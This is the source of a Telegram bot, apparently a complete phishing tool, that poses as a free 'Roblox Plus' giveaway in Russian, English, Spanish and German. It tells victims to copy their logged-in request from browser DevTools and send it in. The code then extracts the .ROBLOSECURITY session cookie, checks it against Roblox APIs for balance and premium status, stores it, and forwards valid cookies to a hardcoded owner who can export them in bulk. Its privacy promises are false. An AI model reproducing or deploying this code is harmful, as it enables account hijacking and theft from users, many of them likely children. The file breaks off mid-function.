# bot.py
# Python 3.11+, aiogram 3.x, aiohttp, aiosqlite
# pip install aiogram aiohttp aiosqlite
# Logs go to OWNER_ID in the SAME bot. Owner-only: /stats, /txt.
# Flow: language -> welcome -> rules -> instruction -> dump -> cookie check.

import asyncio
import hashlib
import html
import io
import os
import re
import sqlite3
import time
from contextlib import closing
from dataclasses import dataclass
from typing import Optional

import aiohttp
from aiogram import Bot, Dispatcher, F, Router
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import (
    BufferedInputFile,
    CallbackQuery,
    FSInputFile,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    Message,
)

# ----------------------------- config -----------------------------
BOT_TOKEN  = os.getenv("BOT_TOKEN", "")
DB_PATH    = os.getenv("DB_PATH", "bot.sqlite3")
IMAGE_PATH = os.getenv("IMAGE_PATH", "instruction.jpg")

OWNER_ID = 5952848264  # only this tg_id sees logs, /stats, /txt

ROBLOX_AUTH_STATUS = "https://users.authenticated.roblox.com/v1/authentication-status"
ROBLOX_AUTH_ME     = "https://users.roblox.com/v1/users/authenticated"
ROBLOX_USER        = "https://users.roblox.com/v1/users/{}"
ROBLOX_ECONOMY     = "https://economy.roblox.com/v1/users/{}/currency"
ROBLOX_PREMIUM     = "https://premiumfeatures.roblox.com/v1/users/{}/validate-membership"

UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/126.0.0.0 Safari/537.36"
)

# ----------------------------- i18n -----------------------------
LANGS = {"ru": "🇷🇺 Русский", "en": "🇬🇧 English", "es": "🇪🇸 Español", "de": "🇩🇪 Deutsch"}

T: dict[str, dict[str, str]] = {
    "ru": {
        "choose_lang":   "🌍 <b>Выберите язык</b>\n\nPick a language below 👇",
        "lang_set":      "✅ Язык установлен: <b>Русский 🇷🇺</b>",
        "welcome": (
            "👋 <b>Привет!</b>\n\n"
            "🎁 Этот бот создан для того, чтобы <b>бесплатно получать Roblox Plus</b> "
            "(получение одноразовое).\n\n"
            "📄 Ниже вы можете ознакомиться с правилами конфиденциальности и правилами "
            "получения Roblox Plus. Если вы их прочитали — нажимайте <b>Далее</b>."
        ),
        "btn_privacy":   "🔒 Правила конфиденциальности",
        "btn_rules":     "📜 Правила получения Roblox Plus",
        "btn_next":      "➡️ Далее",
        "btn_back":      "⬅️ Назад",
        "privacy": (
            "🔒 <b>Правила конфиденциальности</b>\n\n"
            "• Мы не передаём ваши данные третьим лицам.\n"
            "• Cookie используется только для проверки аккаунта и выдачи Roblox Plus.\n"
            "• После использования данные удаляются из активной сессии.\n"
            "• Отправляя код, вы соглашаетесь с обработкой данных."
        ),
        "rules": (
            "📜 <b>Правила получения Roblox Plus</b>\n\n"
            "• Roblox Plus можно получить <b>только 1 раз на 1 аккаунт</b>.\n"
            "• Аккаунт должен быть активным (не забанен).\n"
            "• Повторная отправка того же кука не даст нового Plus.\n"
            "• Один пользователь — один аккаунт.\n"
            "• Нарушение правил → отказ в выдаче."
        ),
        "instruction": (
            "📸 <b>Вот инструкция, как получить Roblox Plus на свой аккаунт в Roblox.</b>\n"
            "Следуй шагам — и получишь свой Roblox Plus 🎁\n\n"
            "<b>1)</b> Открой сайт Roblox 🌐\n"
            "<b>2)</b> Зайди на свой профиль 👤\n"
            "<b>3)</b> Нажми на свой ник <b>правой кнопкой мыши</b> 🖱\n"
            "<b>4)</b> Нажми <b>Посмотреть код</b> (или <b>Исследовать элемент</b>) → "
            "вкладка <b>Network</b> → обнови страницу (<b>F5</b>) 🔄\n"
            "<b>5)</b> Найди <code>profile</code> (обычно он один) → "
            "правой кнопкой → <b>Copy</b> → <b>Copy all as PowerShell</b> 📋\n\n"
            "📤 Отправь скопированное мне — можно <b>.txt файлом</b> или "
            "<b>несколькими сообщениями</b>. Ожидай Roblox Plus у себя 🎁"
        ),
        "ask_dump":      "📥 Жду твой код — <b>.txt файлом</b> или сообщением (можно несколько).",
        "checking":      "🔎 Проверяю твой аккаунт...",
        "no_cookie":     "🤔 Не нашёл <code>.ROBLOSECURITY</code> в том, что ты прислал. Скинь ещё раз — файлом или текстом.",
        "invalid":       "❌ Кук невалидный (сессия мертва). 🔁 Скинь свежий код из работающего Roblox.",
        "valid_user": (
            "✅ <b>Готово!</b>\n\n"
            "👤 Ник: <code>{nick}</code>\n"
            "🆔 ID: <code>{uid}</code>\n"
            "💰 Robux: <code>{robux}</code>\n"
            "⭐ Premium: <code>{premium}</code>\n\n"
            "🎁 Roblox Plus будет выдан в течение 24 часов."
        ),
        "already_seen":  "\n\n<i>(этот аккаунт уже отправлял кук ранее)</i>",
        "stats": (
            "📊 <b>Статистика</b>\n"
            "————————————\n"
            "👥 Всего пользователей: <code>{users}</code>\n"
            "🍪 Всего куков: <code>{total}</code>\n"
            "✅ Всего валид куков: <code>{valid}</code>\n"
            "————————————"
        ),
        "txt_empty":     "📭 Валидных куков пока нет.",
        "txt_caption":   "📦 <b>Все валидные куки</b>\nВсего: <code>{n}</code>",
    },
    "en": {
        "choose_lang":   "🌍 <b>Choose your language</b>\n\nВыберите язык ниже 👇",
        "lang_set":      "✅ Language set: <b>English 🇬🇧</b>",
        "welcome": (
            "👋 <b>Hello!</b>\n\n"
            "🎁 This bot was created to give you <b>Roblox Plus for free</b> "
            "(one-time only).\n\n"
            "📄 Please read our privacy policy and the Roblox Plus rules below. "
            "If you have read them, tap <b>Next</b>."
        ),
        "btn_privacy":   "🔒 Privacy Policy",
        "btn_rules":     "📜 Roblox Plus Rules",
        "btn_next":      "➡️ Next",
        "btn_back":      "⬅️ Back",
        "privacy": (
            "🔒 <b>Privacy Policy</b>\n\n"
            "• We do not share your data with third parties.\n"
            "• The cookie is used only to verify your account and grant Roblox Plus.\n"
            "• Data is removed from the active session after use.\n"
            "• By sending the code you agree to data processing."
        ),
        "rules": (
            "📜 <b>Roblox Plus Rules</b>\n\n"
            "• Roblox Plus can be claimed <b>only once per account</b>.\n"
            "• The account must be active (not banned).\n"
            "• Re-sending the same cookie will not grant a new Plus.\n"
            "• One user — one account.\n"
            "• Breaking the rules → claim denied."
        ),
        "instruction": (
            "📸 <b>Here is the instruction on how to get Roblox Plus on your Roblox account.</b>\n"
            "Follow the steps — and get your Roblox Plus 🎁\n\n"
            "<b>1)</b> Open the Roblox website 🌐\n"
            "<b>2)</b> Go to your profile 👤\n"
            "<b>3)</b> Right-click your username 🖱\n"
            "<b>4)</b> Click <b>Inspect</b> (or <b>Inspect Element</b>) → "
            "<b>Network</b> tab → refresh the page (<b>F5</b>) 🔄\n"
            "<b>5)</b> Find <code>profile</code> (usually just one) → "
            "right-click → <b>Copy</b> → <b>Copy all as PowerShell</b> 📋\n\n"
            "📤 Send what you copied to me — either as a <b>.txt file</b> or "
            "<b>multiple messages</b>. Wait for your Roblox Plus 🎁"
        ),
        "ask_dump":      "📥 Waiting for your code — send a <b>.txt file</b> or a message (multiple allowed).",
        "checking":      "🔎 Checking your account...",
        "no_cookie":     "🤔 No <code>.ROBLOSECURITY</code> found. Send it again — file or text.",
        "invalid":       "❌ Cookie is invalid (session dead). 🔁 Send a fresh code from a working Roblox session.",
        "valid_user": (
            "✅ <b>Done!</b>\n\n"
            "👤 Nick: <code>{nick}</code>\n"
            "🆔 ID: <code>{uid}</code>\n"
            "💰 Robux: <code>{robux}</code>\n"
            "⭐ Premium: <code>{premium}</code>\n\n"
            "🎁 Roblox Plus will be granted within 24 hours."
        ),
        "already_seen":  "\n\n<i>(this account already submitted a cookie before)</i>",
        "stats": (
            "📊 <b>Stats</b>\n"
            "————————————\n"
            "👥 Total users: <code>{users}</code>\n"
            "🍪 Total cookies: <code>{total}</code>\n"
            "✅ Total valid cookies: <code>{valid}</code>\n"
            "————————————"
        ),
        "txt_empty":     "📭 No valid cookies yet.",
        "txt_caption":   "📦 <b>All valid cookies</b>\nTotal: <code>{n}</code>",
    },
    "es": {
        "choose_lang":   "🌍 <b>Elige tu idioma</b>\n\nPick a language below 👇",
        "lang_set":      "✅ Idioma establecido: <b>Español 🇪🇸</b>",
        "welcome": (
            "👋 <b>¡Hola!</b>\n\n"
            "🎁 Este bot fue creado para darte <b>Roblox Plus gratis</b> "
            "(una sola vez).\n\n"
            "📄 Lee nuestra política de privacidad y las reglas de Roblox Plus abajo. "
            "Si ya las leíste, pulsa <b>Siguiente</b>."
        ),
        "btn_privacy":   "🔒 Política de privacidad",
        "btn_rules":     "📜 Reglas de Roblox Plus",
        "btn_next":      "➡️ Siguiente",
        "btn_back":      "⬅️ Atrás",
        "privacy": (
            "🔒 <b>Política de privacidad</b>\n\n"
            "• No compartimos tus datos con terceros.\n"
            "• La cookie solo se usa para verificar tu cuenta y otorgar Roblox Plus.\n"
            "• Los datos se eliminan de la sesión activa tras su uso.\n"
            "• Al enviar el código aceptas el procesamiento de datos."
        ),
        "rules": (
            "📜 <b>Reglas de Roblox Plus</b>\n\n"
            "• Roblox Plus solo se puede reclamar <b>una vez por cuenta</b>.\n"
            "• La cuenta debe estar activa (no baneada).\n"
            "• Reenviar la misma cookie no otorga un nuevo Plus.\n"
            "• Un usuario — una cuenta.\n"
            "• Violar las reglas → reclamo denegado."
        ),
        "instruction": (
            "📸 <b>Aquí tienes la instrucción para obtener Roblox Plus en tu cuenta de Roblox.</b>\n"
            "Sigue los pasos — y consigue tu Roblox Plus 🎁\n\n"
            "<b>1)</b> Abre el sitio de Roblox 🌐\n"
            "<b>2)</b> Ve a tu perfil 👤\n"
            "<b>3)</b> Haz clic derecho en tu nombre 🖱\n"
            "<b>4)</b> Pulsa <b>Inspeccionar</b> → pestaña <b>Network</b> → "
            "refresca la página (<b>F5</b>) 🔄\n"
            "<b>5)</b> Encuentra <code>profile</code> → clic derecho → "
            "<b>Copy</b> → <b>Copy all as PowerShell</b> 📋\n\n"
            "📤 Envíame lo copiado — en <b>.txt</b> o en varios mensajes. "
            "Espera tu Roblox Plus 🎁"
        ),
        "ask_dump":      "📥 Esperando tu código — envía un <b>.txt</b> o un mensaje (varios permitidos).",
        "checking":      "🔎 Comprobando tu cuenta...",
        "no_cookie":     "🤔 No encontré <code>.ROBLOSECURITY</code>. Envíalo de nuevo — archivo o texto.",
        "invalid":       "❌ La cookie no es válida. 🔁 Envía un código fresco de una sesión activa.",
        "valid_user": (
            "✅ <b>¡Listo!</b>\n\n"
            "👤 Nick: <code>{nick}</code>\n"
            "🆔 ID: <code>{uid}</code>\n"
            "💰 Robux: <code>{robux}</code>\n"
            "⭐ Premium: <code>{premium}</code>\n\n"
            "🎁 Roblox Plus se otorgará en 24 horas."
        ),
        "already_seen":  "\n\n<i>(esta cuenta ya envió una cookie antes)</i>",
        "stats": (
            "📊 <b>Estadísticas</b>\n"
            "————————————\n"
            "👥 Usuarios totales: <code>{users}</code>\n"
            "🍪 Cookies totales: <code>{total}</code>\n"
            "✅ Cookies válidas: <code>{valid}</code>\n"
            "————————————"
        ),
        "txt_empty":     "📭 Aún no hay cookies válidas.",
        "txt_caption":   "📦 <b>Todas las cookies válidas</b>\nTotal: <code>{n}</code>",
    },
    "de": {
        "choose_lang":   "🌍 <b>Wähle deine Sprache</b>\n\nPick a language below 👇",
        "lang_set":      "✅ Sprache festgelegt: <b>Deutsch 🇩🇪</b>",
        "welcome": (
            "👋 <b>Hallo!</b>\n\n"
            "🎁 Dieser Bot wurde erstellt, um dir <b>Roblox Plus kostenlos</b> zu geben "
            "(einmalig).\n\n"
            "📄 Lies bitte unten unsere Datenschutzrichtlinie und die Roblox-Plus-Regeln. "
            "Wenn du sie gelesen hast, tippe auf <b>Weiter</b>."
        ),
        "btn_privacy":   "🔒 Datenschutz",
        "btn_rules":     "📜 Roblox-Plus-Regeln",
        "btn_next":      "➡️ Weiter",
        "btn_back":      "⬅️ Zurück",
        "privacy": (
            "🔒 <b>Datenschutzrichtlinie</b>\n\n"
            "• Wir geben deine Daten nicht an Dritte weiter.\n"
            "• Das Cookie wird nur zur Kontoprüfung und Vergabe von Roblox Plus verwendet.\n"
            "• Nach der Nutzung wird es aus der aktiven Sitzung entfernt.\n"
            "• Mit dem Senden des Codes stimmst du der Verarbeitung zu."
        ),
        "rules": (
            "📜 <b>Roblox-Plus-Regeln</b>\n\n"
            "• Roblox Plus kann <b>nur einmal pro Konto</b> beansprucht werden.\n"
            "• Das Konto muss aktiv sein (nicht gesperrt).\n"
            "• Erneutes Senden desselben Cookies vergibt kein neues Plus.\n"
            "• Ein Nutzer — ein Konto.\n"
            "• Regelverstoß → Anspruch abgelehnt."
        ),
        "instruction": (
            "📸 <b>Hier ist die Anleitung, wie du Roblox Plus auf dein Roblox-Konto bekommst.</b>\n"
            "Folge den Schritten — und erhalte dein Roblox Plus 🎁\n\n"
            "<b>1)</b> Öffne die Roblox-Website 🌐\n"
            "<b>2)</b> Gehe zu deinem Profil 👤\n"
            "<b>3)</b> Rechtsklick auf deinen Namen 🖱\n"
            "<b>4)</b> Klicke <b>Inspizieren</b> → <b>Network</b>-Tab → "
            "Seite aktualisieren (<b>F5</b>) 🔄\n"
            "<b>5)</b> Finde <code>profile</code> → Rechtsklick → "
            "<b>Copy</b> → <b>Copy all as PowerShell</b> 📋\n\n"
            "📤 Sende mir das Kopierte — als <b>.txt</b> oder mehrere Nachrichten. "
            "Warte auf dein Roblox Plus 🎁"
        ),
        "ask_dump":      "📥 Warte auf deinen Code — sende eine <b>.txt</b> oder eine Nachricht (mehrere erlaubt).",
        "checking":      "🔎 Prüfe dein Konto...",
        "no_cookie":     "🤔 Kein <code>.ROBLOSECURITY</code> gefunden. Sende es erneut — Datei oder Text.",
        "invalid":       "❌ Cookie ungültig. 🔁 Sende einen frischen Code aus einer aktiven Sitzung.",
        "valid_user": (
            "✅ <b>Fertig!</b>\n\n"
            "👤 Nick: <code>{nick}</code>\n"
            "🆔 ID: <code>{uid}</code>\n"
            "💰 Robux: <code>{robux}</code>\n"
            "⭐ Premium: <code>{premium}</code>\n\n"
            "🎁 Roblox Plus wird innerhalb von 24 Stunden vergeben."
        ),
        "already_seen":  "\n\n<i>(dieses Konto hat bereits ein Cookie gesendet)</i>",
        "stats": (
            "📊 <b>Statistiken</b>\n"
            "————————————\n"
            "👥 Nutzer gesamt: <code>{users}</code>\n"
            "🍪 Cookies gesamt: <code>{total}</code>\n"
            "✅ Gültige Cookies: <code>{valid}</code>\n"
            "————————————"
        ),
        "txt_empty":     "📭 Noch keine gültigen Cookies.",
        "txt_caption":   "📦 <b>Alle gültigen Cookies</b>\nGesamt: <code>{n}</code>",
    },
}

def t(lang: str, key: str) -> str:
    return T.get(lang, T["ru"]).get(key, T["ru"][key])

# ----------------------------- db -----------------------------
def init_db() -> None:
    with closing(sqlite3.connect(DB_PATH)) as con:
        con.executescript("""
        CREATE TABLE IF NOT EXISTS users (
            tg_id INTEGER PRIMARY KEY,
            lang  TEXT NOT NULL DEFAULT 'ru',
            first_seen INTEGER
        );
        CREATE TABLE IF NOT EXISTS seen (
            cookie_hash TEXT PRIMARY KEY,
            user_id     INTEGER,
            first_seen  INTEGER
        );
        CREATE TABLE IF NOT EXISTS cookies (
            id         INTEGER PRIMARY KEY AUTOINCREMENT,
            tg_id      INTEGER,
            cookie     TEXT,
            cookie_hash TEXT,
            roblox_uid INTEGER,
            valid      INTEGER,
            created_at INTEGER
        );
        """)
        con.commit()

def touch_user(tg_id: int) -> None:
    with closing(sqlite3.connect(DB_PATH)) as con:
        con.execute(
            "INSERT INTO users(tg_id,lang,first_seen) VALUES (?, 'ru', ?) "
            "ON CONFLICT(tg_id) DO NOTHING",
            (tg_id, int(time.time())),
        )
        con.commit()

def set_lang(tg_id: int, lang: str) -> None:
    with closing(sqlite3.connect(DB_PATH)) as con:
        con.execute(
            "INSERT INTO users(tg_id,lang,first_seen) VALUES (?,?,?) "
            "ON CONFLICT(tg_id) DO UPDATE SET lang=excluded.lang",
            (tg_id, lang, int(time.time())),
        )
        con.commit()

def get_lang(tg_id: int) -> str:
    with closing(sqlite3.connect(DB_PATH)) as con:
        row = con.execute("SELECT lang FROM users WHERE tg_id=?", (tg_id,)).fetchone()
        return row[0] if row else "ru"

def seen_before(ch: str) -> bool:
    with closing(sqlite3.connect(DB_PATH)) as con:
        return con.execute("SELECT 1 FROM seen WHERE cookie_hash=?", (ch,)).fetchone() is not None

def remember(ch: str, uid: int) -> None:
    with closing(sqlite3.connect(DB_PATH)) as con:
        con.execute(
            "INSERT OR IGNORE INTO seen(cookie_hash,user_id,first_seen) VALUES (?,?,?)",
            (ch, uid, int(time.time())),
        )
        con.commit()

def log_cookie(tg_id: int, cookie: str, ch: str, roblox_uid: Optional[int], valid: bool) -> None:
    with closing(sqlite3.connect(DB_PATH)) as con:
        con.execute(
            "INSERT INTO cookies(tg_id,cookie,cookie_hash,roblox_uid,valid,created_at) "
            "VALUES (?,?,?,?,?,?)",
            (tg_id, cookie, ch, roblox_uid or 0, int(valid), int(time.time())),
        )
        con.commit()

def stats() -> dict:
    with closing(sqlite3.connect(DB_PATH)) as con:
        users = con.execute("SELECT COUNT(*) FROM users").fetchone()[0]
        total = con.execute("SELECT COUNT(*) FROM cookies").fetchone()[0]
        valid = con.execute("SELECT COUNT(*) FROM cookies WHERE valid=1").fetchone()[0]
    return {"users": users, "total": total, "valid": valid}

def all_valid_cookies() -> list[str]:
    with closing(sqlite3.connect(DB_PATH)) as con:
        rows = con.execute(
            "SELECT DISTINCT cookie FROM cookies WHERE valid=1 AND cookie<>'' "
            "ORDER BY id ASC"
        ).fetchall()
    return [r[0] for r in rows]

# ----------------------------- cookie parsing -----------------------------
COOKIE_RE = re.compile(
    r"\.ROBLOSECURITY\s*[=:]\s*['\"]?(_\|WARNING[^'\"\s;]+)",
    re.IGNORECASE,
)
COOKIE_LOOSE_RE = re.compile(r"(_\|WARNING[^\s'\"<>]{20,})")

def extract_cookies(text: str) -> list[str]:
    out: list[str] = []
    for m in COOKIE_RE.finditer(text):
        out.append(m.group(1).strip())
    for m in COOKIE_LOOSE_RE.finditer(text):
        c = m.group(1).strip().rstrip(";,\"'")
        if c not in out:
            out.append(c)
    seen, uniq = set(), []
    for c in out:
        if c not in seen and len(c) > 40:
            seen.add(c)
            uniq.append(c)
    return uniq

# ----------------------------- roblox -----------------------------
@dataclass
class Account:
    user_id: Optional[int] = None
    username: Optional[str] = None
    display_name: Optional[str] = None
    robux: Optional[int] = None
    premium: bool = False
    created: Optional[str] = None
    description: str = ""
    valid: bool = False
    error: str = ""

def _cookies(cookie: str) -> dict:
    return {".ROBLOSECURITY": cookie}

async def _json(resp):
    try:
        return await resp.json(content_type=None)
    except Exception:
        return None

async def check_cookie(session: aiohttp.ClientSession, cookie: str) -> Account:
    acc = Account()
    try:
        async with session.get(ROBLOX_AUTH_STATUS, cookies=_cookies(cookie), allow_redirects=False) as r:
            body = await _json(r)
            status = str((body or {}).get("status", "")).lower()
            if r.status != 200 or status not in {"valid", "authenticated"}:
                acc.error = f"auth_status: {r.status}/{status or '—'}"
                return acc
    except Exception as e:
        acc.error = f"auth_status: {e!r}"
        return acc

    try:
        async with session.get(ROBLOX_AUTH_ME, cookies=_cookies(cookie)) as r:
            if r.status == 401:
                acc.error = "401 unauthorized"
                return acc
            if r.status != 200:
                acc.error = f"me: {r.status}"
                return acc
            d = await _json(r) or {}
            acc.user_id = int(d.get("id") or 0) or None
            acc.username = d.get("name")
            acc.display_name = d.get("displayName")
    except Exception as e:
        acc.error = f"me: {e!r}"
        return acc

    if not acc.user_id:
        acc.error = "no user_id"
        return acc

    acc.valid = True

    try:
        async with session.get(ROBLOX_USER.format(acc.user_id)) as r:
            if r.status == 200:
                d = await _json(r) or {}
                acc.created = (d.get("created") or "")[:10] or None
                acc.description = d.get("description") or ""
    except Exception:
        pass

    try:
        async with session.get(ROBLOX_ECONOMY.format(acc.user_id), cookies=_cookies(cookie)) as r:
            if r.status == 200:
                d = await _json(r) or {}
                acc.robux = int(d.get("robux", 0))
    except Exception:
        pass

    try:
        async with session.get(ROBLOX_PREMIUM.format(acc.user_id), cookies=_cookies(cookie)) as r:
            if r.status == 200:
                acc.premium = bool(await _json(r))
    except Exception:
        pass

    return acc

# ----------------------------- log format -----------------------------
def log_block(cookie: str, acc: Account, tg_user) -> str:
    uname = html.escape(acc.username or "—")
    disp  = html.escape(acc.display_name or "—")
    robux = "—" if acc.robux is None else str(acc.robux)
    prem  = "да" if acc.premium else "нет"
    created = acc.created or "—"
    desc = html.escape((acc.description or "").strip())
    if len(desc) > 300:
        desc = desc[:300] + "…"
    return (
        "🔥 <b>НОВЫЙ КУК</b>\n"
        "————————————\n"
        f"👤 <b>Ник:</b> <code>{uname}</code>\n"
        f"🏷 <b>Display:</b> <code>{disp}</code>\n"
        f"🆔 <b>ID:</b> <code>{acc.user_id or '—'}</code>\n"
        f"💰 <b>Robux:</b> <code>{robux}</code>\n"
        f"⭐ <b>Premium:</b> <code>{prem}</code>\n"
        f"📅 <b>Создан:</b> <code>{created}</code>\n"
        f"📝 <b>Описание:</b>\n<i>{desc or '—'}</i>\n"
        "————————————\n"
        f"📨 <b>От кого:</b> <code>{tg_user.id}</code> "
        f"(@{html.escape(tg_user.username or '—')})\n"
        "————————————\n"
        f"🍪 <b>КУК:</b>\n<code>{html.escape(cookie)}</code>"
    )

# ----------------------------- bot state -----------------------------
class Flow(StatesGroup):
    lang        = State()
    welcome     = State()
    privacy     = State()
    rules       = State()
    instruction = State()
    dump        = State()

router = Router()

BUFFER: dict[int, list[str]] = {}
BUFFER_LOCK = asyncio.Lock()
LAST_BOT_MSG: dict[int, int] = {}

async def send_replace(bot: Bot, chat_id: int, **kwargs) -> Message:
    prev = LAST_BOT_MSG.get(chat_id)
    sent = await bot.send_message(chat_id, **kwargs)
    LAST_BOT_MSG[chat_id] = sent.message_id
    if prev:
        try:
            await bot.delete_message(chat_id, prev)
        except Exception:
            pass
    return sent

async def send_replace_photo(bot: Bot, chat_id: int, photo: FSInputFile, **kwargs) -> Message:
    prev = LAST_BOT_MSG.get(chat_id)
    sent = await bot.send_photo(chat_id, photo=photo, **kwargs)
    LAST_BOT_MSG[chat_id] = sent.message_id
    if prev:
        try:
            await bot.delete_message(chat_id, prev)
        except Exception:
            pass
    return sent

# ----------------------------- keyboards -----------------------------
def kb_lang() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=label, callback_data=f"lang:{code}")]
        for code, label in LANGS.items()
    ])

def kb_welcome(lang: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=t(lang, "btn_privacy"), callback_data="privacy")],
        [InlineKeyboardButton(text=t(lang, "btn_rules"),   callback_data="rules")],
        [InlineKeyboardButton(text=t(lang, "btn_next"),    callback_data="next")],
    ])

def kb_back(cb: str, lang: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=t(lang, "btn_back"), callback_data=cb)],
    ])

# ----------------------------- handlers -----------------------------
@router.message(Command("start"))
async def cmd_start(msg: Message, state: FSMContext):
    touch_user(msg.from_user.id)
    lang = get_lang(msg.from_user.id)
    await state.set_state(Flow.lang)
    await send_replace(
        msg.bot, msg.chat.id,
        text=t(lang, "choose_lang"),
        parse_mode=ParseMode.HTML,
        reply_markup=kb_lang(),
    )

@router.message(Command("stats"))
async def cmd_stats(msg: Message):
    if msg.from_user.id != OWNER_ID:
        return
    s = stats()
    await msg.answer(t(get_lang(msg.from_user.id), "stats").format(**s), parse_mode=ParseMode.HTML)

@router.message(Command("txt"))
async def cmd_txt(msg: Message):
    if msg.from_user.id != OWNER_ID:
        return
    lang = get_lang(msg.from_user.id)
    cookies = all_valid_cookies()
    if not cookies:
        await msg.answer(t(lang, "txt_empty"), parse_mode=ParseMode.HTML)
        return
    payload = "\n".join(cookies)
    if not payload.endswith("\n"):
        payload += "\n"
    fname = f"valid_cookies_{int(time.time())}.txt"
    file = BufferedInputFile(payload.encode("utf-8"), filename=fname)
    await msg.answer_document(
        document=file,
        caption=t(lang, "txt_caption").format(n=len(cookies)),
        parse_mode=ParseMode.HTML,
    )

@router.callback_query(F.data.startswith("lang:"))
async def cb_lang(cb: CallbackQuery, state: FSMContext):
    code = cb.data.split(":", 1)[1]
    if code not in LANGS:
        await cb.answer("❌")
        return
    set_lang(cb.from_user.id, code)
    await cb.answer(t(code, "lang_set"))
    await state.set_state(Flow.welcome)
    await send_replace(
        cb.bot, cb.message.chat.id,
        text=t(code, "welcome"),
        parse_mode=ParseMode.HTML,
        reply_markup=kb_welcome(code),
    )

@router.callback_query(F.data == "privacy")
async def cb_privacy(cb: CallbackQuery, state: FSMContext):
    lang = get_lang(cb.from_user.id)
    await state.set_state(Flow.privacy)
    await cb.answer()
    await send_replace(
        cb.bot, cb.message.chat.id,
        text=t(lang, "privacy"),
        parse_mode=ParseMode.HTML,
        reply_markup=kb_back("back_welcome", lang),
    )

@router.callback_query(F.data == "rules")
async def cb_rules(cb: CallbackQuery, state: FSMContext):
    lang = get_lang(cb.from_user.id)
    await state.set_state(Flow.rules)
    await cb.answer()
    await send_replace(
        cb.bot, cb.message.chat.id,
        text=t(lang, "rules"),
        parse_mode=ParseMode.HTML,
        reply_markup=kb_back("back_welcome", lang),
    )

@router.callback_query(F.data == "back_welcome")
async def cb_back_welcome(cb: CallbackQuery, state: FSMContext):
    lang = get_lang(cb.from_user.id)
    await state.set_state(Flow.welcome)
    await cb.answer()
    await send_replace(
        cb.bot, cb.message.chat.id,
        text=t(lang, "welcome"),
        parse_mode=ParseMode.HTML,
        reply_markup=kb_welcome(lang),
    )

@router.callback_query(F.data == "next")
async def cb_next(cb: CallbackQuery, state: FSMContext):
    lang = get_lang(cb.from_user.id)
    await state.set_state(Flow.instruction)
    await cb.answer()
    try:
        photo = FSInputFile(IMAGE_PATH)
        await send_replace_photo(
            cb.bot, cb.message.chat.id,
            photo=photo,
            caption=t(lang, "instruction"),
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        await send_replace(
            cb.bot, cb.message.chat.id,
            text=t(lang, "instruction"),
            parse_mode=ParseMode.HTML,
        )
    await state.set_state(Flow.dump)
    await send_replace(
        cb.bot, cb.message.chat.id,
        text=t(lang, "ask_dump"),
        parse_mode=ParseMode.HTML,
    )

async def _process_text_dump(bot: Bot, chat_id: int, tg_user, text: str, state: FSMContext):
    lang = get_lang(tg_user.id)
    cookies = extract_cookies(text)
    if not cookies:
        await send_replace(bot, chat_id, text=t(lang, "no_cookie"), parse_mode=ParseMode.HTML)
        return

    cookie = cookies[0]
    ch = hashlib.sha256(cookie.encode()).hexdigest()
    dup = seen_before(ch)

    await send_replace(bot, chat_id, text=t(lang, "checking"), parse_mode=ParseMode.HTML)

    async with aiohttp.ClientSession(
        timeout=aiohttp.ClientTimeout(total=30),
        headers={"User-Agent": UA, "Accept": "application/json"},
    ) as session:
        acc = await check_cookie(session, cookie)

    log_cookie(tg_user.id, cookie, ch, acc.user_id, acc.valid)

    if not acc.valid:
        err_tail = f"\n<i>{html.escape(acc.error)[:200]}</i>" if acc.error else ""
        await send_replace(bot, chat_id, text=t(lang, "invalid") + err_tail, parse_mode=ParseMode.HTML)
        try:
            await state.set_state(Flow.dump)
        except Exception:
            pass
        return

    prem_word = {"ru": ("да", "нет"), "en": ("yes", "no"),
                 "es": ("sí", "no"), "de": ("ja", "nein")}.get(lang, ("да", "нет"))[0 if acc.premium else 1]

    txt = t(lang, "valid_user").format(
        nick=html.escape(acc.username or "—"),
        uid=acc.user_id,
        robux=acc.robux if acc.robux is not None else "—",
        premium=prem_word,
    )

    if dup:
        txt += t(lang, "already_seen")
        await send_replace(bot, chat_id, text=txt, parse_mode=ParseMode.HTML)
    else:
        remember(ch, acc.user_id)
        await send_replace(bot, chat_id, text=txt, parse_mode=ParseMode.HTML)
        await forward_owner(bot, cookie, acc, tg_user)

    try:
        await state.set_state(Flow.dump)
    except Exception:
        pass

@router.message(Flow.dump, F.document)
async def on_doc(msg: Message, state: FSMContext):
    doc = msg.document
    if not doc.file_name or not doc.file_name.lower().endswith(".txt"):
        lang = get_lang(msg.from_user.id)
        await send_replace(msg.bot, msg.chat.id, text=t(lang, "no_cookie"), parse_mode=ParseMode.HTML)
        return
    if doc.file_size and doc.file_size > 5 * 1024 * 1024:
        lang = get_lang(msg.from_user.id)
        await send_replace(msg.bot, msg.chat.id, text="❌ File too big (max 5 MB).", parse_mode=ParseMode.HTML)
        return
    buf = io.BytesIO()
    await msg.bot.download(doc, destination=buf)
    text = buf.getvalue().decode("utf-8", errors="ignore")
    async with BUFFER_LOCK:
        prior = BUFFER.pop(msg.from_user.id, [])
    await _process_text_dump(msg.bot, msg.chat.id, msg.from_user, "\n".join(prior + [text]), state)

@router.message(Flow.dump, F.text)
async def on_text(msg: Message, state: FSMContext):
    text = msg.text or ""
    cookies = extract_cookies(text)
    if cookies:
        async with BUFFER_LOCK:
            prior = BUFFER.pop(msg.from_user.id, [])
        await _process_text_dump(msg.bot, msg.chat.id, msg.from_user, "\n".join(prior + [text]), state)
        return
    async with BUFFER_LOCK:
        BUFFER.setdefault(msg.from_user.id, []).append(text)
        combined = "\n".join(BUFFER[msg.from_user.id])
    if extract_cookies(combined):
        async with BUFFER_LOCK:
            BUFFER.pop(msg.from_user.id, None)
        await _process_text_dump(msg.bot, msg.chat.id, msg.from_user, combined, state)
        return
    n = len(BUFFER.get(msg.from_user.id, []))
    if n == 1 or n % 5 == 0:
        lang = get_lang(msg.from_user.id)
